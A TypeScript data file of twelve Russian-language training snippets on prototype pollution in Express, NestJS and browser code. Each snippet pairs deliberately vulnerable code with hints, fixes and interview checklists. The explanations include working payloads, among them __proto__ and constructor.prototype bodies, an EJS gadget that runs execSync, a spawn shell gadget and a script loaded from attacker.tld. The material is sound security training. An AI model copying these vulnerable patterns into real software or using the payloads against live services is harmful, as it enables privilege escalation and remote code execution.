import type { Snippet } from '../types/domain'

export const PROTOTYPE_POLLUTION_SNIPPETS: Snippet[] = [
  {
    id: 'js-proto-deepmerge-01',
    title: 'Node.js (Express): Рекурсивное слияние настроек через deepMerge (__proto__)',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'junior',
    tags: ['javascript', 'nodejs', 'express', 'deepmerge'],
    isVulnerable: true,
    vulnerableLines: [10, 15, 17],
    code: `const express = require('express');
const app = express();
app.use(express.json());

function isPlainObject(val) {
  return typeof val === 'object' && val !== null && !Array.isArray(val);
}

function deepMerge(target, source) {
  for (const key of Object.keys(source)) {
    if (isPlainObject(source[key])) {
      if (!target[key]) {
        target[key] = {};
      }
      deepMerge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

app.post('/api/v1/profile/preferences', (req, res) => {
  const preferences = { theme: 'light', notifications: { email: true } };
  deepMerge(preferences, req.body);
  res.json({ status: 'saved', preferences });
});`,
    hints: [
      'JSON.parse в express.json() создаёт ключ "__proto__" как собственное свойство объекта.',
      'Что возвращает target["__proto__"] при рекурсивном обходе Object.keys(source)?',
      'target["__proto__"] указывает на Object.prototype, и deepMerge загрязняет прототип всех объектов процесса.',
    ],
    explanation: {
      rootCause:
        'JSON.parse создаёт "__proto__" как собственное перечисляемое свойство req.body. При обращении target["__proto__"] возвращается Object.prototype, и deepMerge записывает в него свойства.',
      exploitation:
        'Отправка {"__proto__": {"isAdmin": true}} загрязняет Object.prototype.isAdmin для всего Node.js-процесса.',
      fixCode: `const FORBIDDEN_KEYS = new Set(['__proto__', 'constructor', 'prototype']);
// внутри цикла:
if (FORBIDDEN_KEYS.has(key)) continue;`,
      fixNotes:
        'Игнорируйте ключи __proto__, constructor и prototype при обходе входного объекта (а также используйте Object.hasOwn при чтении/записи).',
      interviewChecklist: [
        'Объяснить, почему JSON.parse создаёт "__proto__" как own property',
        'Показать загрязнение Object.prototype через target["__proto__"]',
        'Блокировать __proto__, constructor, prototype',
      ],
    },
  },
  {
    id: 'js-proto-constructor-bypass-02',
    title: 'Node.js (Express): Обход фильтра __proto__ через цепочку constructor.prototype',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'middle',
    tags: ['javascript', 'nodejs', 'constructor-prototype'],
    isVulnerable: true,
    vulnerableLines: [3, 15],
    code: `function mergeConfig(target, patch) {
  for (const key of Object.keys(patch)) {
    if (key === '__proto__') {
      continue;
    }

    if (
      typeof patch[key] === 'object' &&
      patch[key] !== null &&
      !Array.isArray(patch[key])
    ) {
      if (typeof target[key] !== 'object' || target[key] === null) {
        target[key] = {};
      }
      mergeConfig(target[key], patch[key]);
    } else {
      target[key] = patch[key];
    }
  }
  return target;
}`,
    hints: [
      'Фильтр key === "__proto__" уже стоит. Как ещё добраться до Object.prototype в JS?',
      'У любого объекта target["constructor"] — это Object, а target["constructor"]["prototype"] — это Object.prototype.',
      'Пейлоад {"constructor": {"prototype": {"isAdmin": true}}} обходит этот фильтр.',
    ],
    explanation: {
      rootCause:
        'Блокировка только ключа __proto__ не защищает от цепочки target["constructor"]["prototype"], которая ведёт к тому же Object.prototype.',
      exploitation:
        'Передача {"constructor": {"prototype": {"isAdmin": true}}} обходит if (key === "__proto__") и загрязняет Object.prototype.',
      fixCode: `const BLOCKED = new Set(['__proto__', 'constructor', 'prototype']);
if (BLOCKED.has(key)) continue;`,
      fixNotes:
        'Блокируйте все три ключа (__proto__, constructor, prototype) и при возможности создавайте целевой объект через Object.create(null).',
      interviewChecklist: [
        'Показать обход фильтра __proto__ через constructor.prototype',
        'Добавить constructor и prototype в список запрещённых ключей',
      ],
    },
  },
  {
    id: 'ts-proto-setbypath-03',
    title: 'TypeScript (Express): Запись по вложенному строковому пути в setByPath',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'junior',
    tags: ['typescript', 'nodejs', 'setbypath'],
    isVulnerable: true,
    vulnerableLines: [8, 12, 15],
    code: `import { Request, Response } from 'express';

function setByPath(obj: Record<string, any>, path: string, value: unknown): void {
  const parts = path.split('.');
  let current = obj;

  for (let i = 0; i < parts.length - 1; i++) {
    const part = parts[i];
    if (typeof current[part] !== 'object' || current[part] === null) {
      current[part] = {};
    }
    current = current[part];
  }

  current[parts[parts.length - 1]] = value;
}

export function patchSettingHandler(req: Request, res: Response) {
  const { path, value } = req.body;
  if (typeof path !== 'string') {
    return res.status(400).json({ error: 'Invalid path' });
  }

  const userSettings: Record<string, any> = { locale: 'ru' };
  setByPath(userSettings, path, value);

  return res.json({ updated: true });
}`,
    hints: [
      'Что произойдёт при передаче path = "__proto__.polluted" или "constructor.prototype.polluted"?',
      'Цикл спускается по цепочке прототипов current = current[part] без проверки имени сегмента.',
      'Нужно блокировать сегменты __proto__, constructor, prototype и проверять Object.hasOwn.',
    ],
    explanation: {
      rootCause:
        'Функция setByPath не проверяет сегменты пути на __proto__, constructor и prototype при навигации current = current[part].',
      exploitation:
        'Запрос {"path": "__proto__.isAdmin", "value": true} записывает isAdmin = true в Object.prototype.',
      fixCode: `const FORBIDDEN = new Set(['__proto__', 'constructor', 'prototype']);
if (parts.some((p) => FORBIDDEN.has(p))) {
  throw new Error('Forbidden path segment');
}`,
      fixNotes:
        'Проверяйте каждый сегмент пути на отсутствие в ["__proto__", "constructor", "prototype"] и используйте Object.hasOwn(current, part).',
      interviewChecklist: [
        'Указать на path = "__proto__.x" / "constructor.prototype.x"',
        'Запретить опасные сегменты пути и использовать Object.hasOwn',
      ],
    },
  },
  {
    id: 'js-proto-query-parser-04',
    title: 'Node.js (Express): Самописный парсер query-строки с квадратными скобками',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'middle',
    tags: ['javascript', 'nodejs', 'query-parser'],
    isVulnerable: true,
    vulnerableLines: [14, 17],
    code: `function parseNestedQuery(queryString) {
  const result = {};
  const pairs = queryString.split('&');

  for (const pair of pairs) {
    if (!pair) continue;
    const [rawKey, rawVal = ''] = pair.split('=');
    const key = decodeURIComponent(rawKey);
    const val = decodeURIComponent(rawVal);

    const match = key.match(/^([^\\[]+)\\[([^\\]]+)\\]$/);
    if (match) {
      const [, root, nested] = match;
      if (!result[root]) {
        result[root] = {};
      }
      result[root][nested] = val;
    } else {
      result[key] = val;
    }
  }

  return result;
}`,
    hints: [
      'Что вернёт match для строки ?__proto__[role]=superadmin?',
      'root = "__proto__", nested = "role". result["__proto__"] разрешается в Object.prototype!',
      'Используйте URLSearchParams, qs с allowPrototypes: false, и/или Object.create(null).',
    ],
    explanation: {
      rootCause:
        'Самописный парсер query-строки записывает вложенные ключи в обычный объект {} без фильтрации __proto__, constructor и prototype.',
      exploitation:
        'Query-строка ?__proto__[role]=superadmin устанавливает Object.prototype.role = "superadmin".',
      fixCode: `// Использовать встроенный URLSearchParams или qs.parse(qs, { allowPrototypes: false })
// + создавать контейнер через Object.create(null) и проверять root/nested`,
      fixNotes:
        'Используйте встроенный URLSearchParams или библиотеку qs с allowPrototypes: false, а корневой контейнер создавайте через Object.create(null).',
      interviewChecklist: [
        'Показать эксплойт ?__proto__[role]=superadmin',
        'Предложить URLSearchParams / qs (allowPrototypes: false) / Object.create(null)',
      ],
    },
  },
  {
    id: 'ts-proto-gadget-auth-05',
    title: 'TypeScript (Express): Обход проверки прав доступа при чтении отсутствующего свойства (Gadget)',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'middle',
    tags: ['typescript', 'nodejs', 'gadget', 'authorization'],
    isVulnerable: true,
    vulnerableLines: [25],
    code: `import { Request, Response, NextFunction } from 'express';

interface SessionUser {
  id: number;
  email: string;
  isAdmin?: boolean;
}

function loadSessionUser(req: Request): SessionUser | null {
  if (!req.headers['x-user-id']) {
    return null;
  }
  return {
    id: Number(req.headers['x-user-id']),
    email: 'seller@example.ru',
  };
}

export function requireAdmin(req: Request, res: Response, next: NextFunction) {
  const user = loadSessionUser(req);
  if (!user) {
    return res.status(401).json({ error: 'Unauthorized' });
  }

  if (user.isAdmin) {
    return next();
  }

  return res.status(403).json({ error: 'Admin access required' });
}`,
    hints: [
      'В loadSessionUser объект user не имеет собственного свойства isAdmin.',
      'Где JS-движок будет искать user.isAdmin, если его нет на самом объекте user?',
      'По цепочке прототипов (Object.prototype.isAdmin)! Используйте Object.hasOwn(user, "isAdmin") && user.isAdmin === true.',
    ],
    explanation: {
      rootCause:
        'Объект user не имеет собственного поля isAdmin, поэтому при наличии Prototype Pollution в любом другом месте приложения user.isAdmin считывается из Object.prototype.',
      exploitation:
        'После загрязнения Object.prototype.isAdmin = true через другой эндпоинт любой авторизованный пользователь проходит middleware requireAdmin.',
      fixCode: `if (Object.hasOwn(user, 'isAdmin') && user.isAdmin === true) {
  return next();
}`,
      fixNotes:
        'Помимо устранения точки загрязнения прототипа, проверяйте критичные флаги через Object.hasOwn(user, "isAdmin") && user.isAdmin === true (и явно задавайте isAdmin: false по умолчанию).',
      interviewChecklist: [
        'Понимать концепцию Prototype Pollution Gadget при чтении опциональных полей',
        'Предложить Object.hasOwn(...) и явную инициализацию isAdmin: false',
      ],
    },
  },
  {
    id: 'js-proto-gadget-spawn-06',
    title: 'Node.js (child_process.spawn): Эскалация Prototype Pollution в RCE через опции процесса',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'senior',
    tags: ['javascript', 'nodejs', 'spawn', 'rce-gadget'],
    isVulnerable: true,
    vulnerableLines: [5],
    code: `const { spawn } = require('node:child_process');

function generateThumbnail(inputFile, outputFile) {
  return new Promise((resolve, reject) => {
    const proc = spawn('convert', [inputFile, '-resize', '200x200', outputFile], {
      stdio: 'ignore',
    });

    proc.on('error', reject);
    proc.on('close', (code) => {
      if (code === 0) resolve();
      else reject(new Error(\`Exit code \${code}\`));
    });
  });
}`,
    hints: [
      'Вызов spawn("convert", [...], { stdio: "ignore" }) выглядит безопасно. Как здесь может помочь Prototype Pollution?',
      'spawn считывает из объекта опций свойства shell, env, argv0 и cwd, не проверяя Object.hasOwn!',
      'Загрязнение Object.prototype.shell = "/bin/sh" и Object.prototype.env превращает этот вызов в RCE.',
    ],
    explanation: {
      rootCause:
        'В Node.js child_process.spawn считывает опции shell, env, cwd без проверки собственных свойств объекта. Переданный объект опций { stdio: "ignore" } наследует от Object.prototype.',
      exploitation:
        'При наличии Prototype Pollution злоумышленник задаёт Object.prototype.shell = "/bin/sh" и Object.prototype.env = { NODE_OPTIONS: "--require /tmp/pwn.js" }, получая RCE при вызове spawn.',
      fixCode: `const spawnOpts = Object.assign(Object.create(null), {
  stdio: 'ignore',
  shell: false,
});
const proc = spawn('convert', [inputFile, '-resize', '200x200', outputFile], spawnOpts);`,
      fixNotes:
        'Передавайте в spawn объект опций без прототипа (Object.create(null)) с явно заданным shell: false.',
      interviewChecklist: [
        'Знать классический Node.js RCE-гаджет через spawn options (shell/env) при Prototype Pollution',
        'Использовать Object.create(null) + shell: false',
      ],
    },
  },
  {
    id: 'js-proto-gadget-ejs-07',
    title: 'Node.js (EJS): Выполнение кода через унаследованные опции шаблонизатора',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'senior',
    tags: ['javascript', 'nodejs', 'ejs', 'rce-gadget'],
    isVulnerable: true,
    vulnerableLines: [7],
    code: `const ejs = require('ejs');
const express = require('express');
const app = express();

app.get('/welcome', (req, res) => {
  const name = String(req.query.name || 'Гость');
  const html = ejs.render('<h1>Привет, <%= name %>!</h1>', { name }, { cache: false });
  res.send(html);
});`,
    hints: [
      'Шаблон статичный и <%= name %> экранируется. Откуда здесь RCE при Prototype Pollution?',
      'Устаревшие версии EJS читают из объекта опций { cache: false } свойства outputFunctionName и escapeFunction.',
      'Если их нет в объекте опций, они берутся из Object.prototype и подставляются в генерируемую JS-функцию шаблона!',
    ],
    explanation: {
      rootCause:
        'Устаревшие версии EJS считывают опции outputFunctionName / escapeFunction из объекта настроек без hasOwnProperty-проверки, позволяя через Prototype Pollution внедрить JS-код в компилируемый шаблон.',
      exploitation:
        'Загрязнение Object.prototype.outputFunctionName = "x;process.mainModule.require(\'child_process\').execSync(\'id\');s" вызывает RCE при рендере любого EJS-шаблона.',
      fixCode: `const opts = Object.assign(Object.create(null), { cache: false });
const html = ejs.render('<h1>Привет, <%= name %>!</h1>', { name }, opts);`,
      fixNotes:
        'Обновляйте EJS до актуальных версий, устраняйте источник Prototype Pollution и передавайте опции на базе Object.create(null).',
      interviewChecklist: [
        'Знать EJS gadget (outputFunctionName / escapeFunction) при Prototype Pollution',
        'Обновлять EJS и передавать опции через Object.create(null)',
      ],
    },
  },
  {
    id: 'js-proto-json-merge-patch-08',
    title: 'Node.js (JSON Merge Patch RFC 7396): Применение патча к конфигурации сервиса',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'middle',
    tags: ['javascript', 'nodejs', 'rfc7396'],
    isVulnerable: true,
    vulnerableLines: [10, 15],
    code: `function applyJsonMergePatch(target, patch) {
  if (typeof patch !== 'object' || patch === null || Array.isArray(patch)) {
    return patch;
  }

  if (typeof target !== 'object' || target === null || Array.isArray(target)) {
    target = {};
  }

  for (const key of Object.keys(patch)) {
    const value = patch[key];
    if (value === null) {
      delete target[key];
    } else {
      target[key] = applyJsonMergePatch(target[key], value);
    }
  }

  return target;
}`,
    hints: [
      'Стандартный алгоритм RFC 7396 перебирает Object.keys(patch).',
      'Если patch содержит ключ "__proto__" или "constructor", он не фильтруется.',
      'Передача {"__proto__": {"polluted": true}} модифицирует Object.prototype.',
    ],
    explanation: {
      rootCause:
        'Реализация RFC 7396 переносит все ключи из распарсенного JSON-патча без фильтрации __proto__, constructor и prototype.',
      exploitation:
        'Отправка JSON Merge Patch с ключом "__proto__" и вложенным объектом загрязняет глобальный Object.prototype.',
      fixCode: `const FORBIDDEN = new Set(['__proto__', 'constructor', 'prototype']);
for (const key of Object.keys(patch)) {
  if (FORBIDDEN.has(key)) continue;
  ...
}`,
      fixNotes:
        'Явно отфильтровывайте __proto__, constructor и prototype в цикле применения патча.',
      interviewChecklist: [
        'Найти незащищённый цикл Object.keys(patch) в RFC 7396',
        'Добавить проверку запрещённых ключей __proto__, constructor, prototype',
      ],
    },
  },
  {
    id: 'ts-proto-nestjs-mergedeep-09',
    title: 'TypeScript (NestJS): Передача невалидированного @Body() в рекурсивный mergeDeep',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'middle',
    tags: ['typescript', 'nestjs', 'dto', 'mergedeep'],
    isVulnerable: true,
    vulnerableLines: [4, 7, 18],
    code: `import { Body, Controller, Patch } from '@nestjs/common';

function mergeDeep(dst: Record<string, any>, src: Record<string, any>) {
  for (const key of Object.keys(src)) {
    if (src[key] && typeof src[key] === 'object' && !Array.isArray(src[key])) {
      dst[key] = dst[key] || {};
      mergeDeep(dst[key], src[key]);
    } else {
      dst[key] = src[key];
    }
  }
  return dst;
}

@Controller('api/v1/account')
export class AccountPreferencesController {
  @Patch('ui')
  updateUiSettings(@Body() payload: Record<string, any>) {
    const current = { sidebarCollapsed: false };
    const updated = mergeDeep(current, payload);
    return { settings: updated };
  }
}`,
    hints: [
      'Почему NestJS ValidationPipe здесь не отфильтрует лишние поля в @Body()?',
      'Тип параметра payload указан как Record<string, any> вместо строгого DTO-класса с декораторами class-validator.',
      'А внутри mergeDeep нет защиты от __proto__, constructor и prototype.',
    ],
    explanation: {
      rootCause:
        'Использование Record<string, any> в @Body() отключает whitelist-фильтрацию NestJS ValidationPipe, а функция mergeDeep не блокирует __proto__, constructor и prototype.',
      exploitation:
        'Отправка PATCH /api/v1/account/ui с {"__proto__": {"polluted": true}} загрязняет Object.prototype на сервере.',
      fixCode: `// 1) Описать строгий DTO-класс с class-validator + ValidationPipe({ whitelist: true, forbidNonWhitelisted: true })
// 2) Внутри mergeDeep игнорировать __proto__, constructor, prototype`,
      fixNotes:
        'Описывайте входные данные через строгие DTO-классы, включайте ValidationPipe({ whitelist: true, forbidNonWhitelisted: true }) и фильтруйте опасные ключи в mergeDeep.',
      interviewChecklist: [
        'Отметить Record<string, any> (обход ValidationPipe) + небезопасный mergeDeep',
        'Предложить строгий DTO + whitelist ValidationPipe + фильтр ключей',
      ],
    },
  },
  {
    id: 'ts-proto-dom-xss-10',
    title: 'TypeScript (Browser DOM): Client-side Prototype Pollution в DOM XSS через URL-параметры',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'middle',
    tags: ['typescript', 'browser-dom', 'dom-xss'],
    isVulnerable: true,
    vulnerableLines: [9, 10, 27],
    code: `function getQueryObject(): Record<string, any> {
  const out: Record<string, any> = {};
  const search = window.location.search.slice(1);
  for (const part of search.split('&')) {
    if (!part) continue;
    const [k, v] = part.split('=').map(decodeURIComponent);
    const match = k.match(/^(.+)\\[(.+)\\]$/);
    if (match) {
      out[match[1]] = out[match[1]] || {};
      out[match[1]][match[2]] = v;
    } else {
      out[k] = v;
    }
  }
  return out;
}

export function initTrackingWidget(): void {
  const params = getQueryObject();
  const widgetConfig: { cdnHost?: string } = {};

  if (typeof params.region === 'string') {
    console.log('Region:', params.region);
  }

  const script = document.createElement('script');
  script.src = \`\${widgetConfig.cdnHost || 'https://cdn.example.ru'}/tracker.js\`;
  document.head.appendChild(script);
}`,
    hints: [
      'Посмотрите на getQueryObject() и на то, откуда берётся widgetConfig.cdnHost.',
      'Ссылка ?__proto__[cdnHost]=https://attacker.tld записывает cdnHost в Object.prototype.',
      'Так как у widgetConfig нет собственного свойства cdnHost, загружается скрипт с attacker.tld (Client-side Prototype Pollution -> DOM XSS).',
    ],
    explanation: {
      rootCause:
        'Парсер URL-параметров getQueryObject() позволяет через ?__proto__[cdnHost]=... загрязнить Object.prototype.cdnHost, что используется как гаджет при формировании script.src.',
      exploitation:
        'Переход по ссылке ?__proto__[cdnHost]=https://attacker.tld загружает вредоносный tracker.js с домена атакующего (DOM XSS).',
      fixCode: `// Использовать URLSearchParams вместо самописного парсера,
// создавать out = Object.create(null) и блокировать __proto__/constructor/prototype`,
      fixNotes:
        'Используйте URLSearchParams, создавайте результирующий объект через Object.create(null) и фильтруйте опасные ключи.',
      interviewChecklist: [
        'Связать Client-side Prototype Pollution в getQueryObject() с гаджетом script.src',
        'Предложить URLSearchParams / Object.create(null) и фильтр ключей',
      ],
    },
  },
  {
    id: 'ts-proto-gadget-search-options-11',
    title: 'TypeScript (Node.js): Влияние Prototype Pollution на необязательные поля в настройках запроса',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'middle',
    tags: ['typescript', 'nodejs', 'gadget'],
    isVulnerable: true,
    vulnerableLines: [9],
    code: `interface SearchOptions {
  limit: number;
  includeHidden?: boolean;
}

export function buildCatalogQuery(categoryId: number) {
  const options: SearchOptions = { limit: 25 };

  if (options.includeHidden) {
    return \`SELECT * FROM adverts WHERE category_id = \${categoryId} LIMIT \${options.limit}\`;
  }

  return \`SELECT * FROM adverts WHERE category_id = \${categoryId} AND is_hidden = false LIMIT \${options.limit}\`;
}`,
    hints: [
      'Свойство includeHidden не задано в объекте options = { limit: 25 }.',
      'При наличии Prototype Pollution в другом модуле приложения Object.prototype.includeHidden = true затронет эту функцию.',
      'Инициализируйте includeHidden: false явно или проверяйте Object.hasOwn(options, "includeHidden").',
    ],
    explanation: {
      rootCause:
        'Проверка необязательного свойства options.includeHidden без явной инициализации или Object.hasOwn считывает значение из Object.prototype при его загрязнении в любом другом месте процесса.',
      exploitation:
        'После загрязнения Object.prototype.includeHidden = true любой пользователь начинает видеть скрытые/удалённые объявления.',
      fixCode: `const options: SearchOptions = { limit: 25, includeHidden: false };
// или Object.hasOwn(options, 'includeHidden') && options.includeHidden`,
      fixNotes:
        'Явно инициализируйте булевые флаги (includeHidden: false), используйте Object.create(null) для опций или проверяйте Object.hasOwn.',
      interviewChecklist: [
        'Понять, как однопоточный event loop Node.js делает Prototype Pollution глобальным',
        'Явно задавать дефолтные свойства или проверять Object.hasOwn',
      ],
    },
  },
  {
    id: 'js-proto-for-in-clone-12',
    title: 'Node.js: Клонирование объекта через for ... in при обработке метаданных',
    language: 'javascript',
    category: 'prototype-pollution',
    difficulty: 'junior',
    tags: ['javascript', 'nodejs', 'for-in', 'clone'],
    isVulnerable: true,
    vulnerableLines: [7, 8],
    code: `function cloneMetadata(input) {
  if (typeof input !== 'object' || input === null) {
    return input;
  }

  const copy = Array.isArray(input) ? [] : {};
  for (const key in input) {
    copy[key] = cloneMetadata(input[key]);
  }
  return copy;
}

function attachOrderMetadata(order, userMeta) {
  order.meta = cloneMetadata(userMeta);
  return order;
}`,
    hints: [
      'Чем опасен цикл for (const key in input) при клонировании JSON-объекта?',
      'for...in перебирает свойства по цепочке прототипов, а также захватывает собственный ключ "__proto__" из JSON.parse.',
      'Используйте Object.keys(input) с явным пропуском __proto__, constructor и prototype.',
    ],
    explanation: {
      rootCause:
        'Цикл for...in перебирает перечисляемые свойства по цепочке прототипов и захватывает собственный ключ "__proto__" из JSON.parse, позволяя изменить прототип или провести Prototype Pollution при слиянии.',
      exploitation:
        'Передача {"__proto__": {"polluted": true}} в userMeta при копировании/дальнейшем слиянии загрязняет прототип.',
      fixCode: `const FORBIDDEN = new Set(['__proto__', 'constructor', 'prototype']);
for (const key of Object.keys(input)) {
  if (FORBIDDEN.has(key)) continue;
  copy[key] = cloneMetadata(input[key]);
}`,
      fixNotes:
        'Для копирования пользовательских структур используйте Object.keys(input) (или structuredClone) с явным пропуском __proto__, constructor и prototype.',
      interviewChecklist: [
        'Указать на риски for...in (перебор прототипа + __proto__)',
        'Заменить на Object.keys(input) + фильтр __proto__, constructor, prototype',
      ],
    },
  },
]
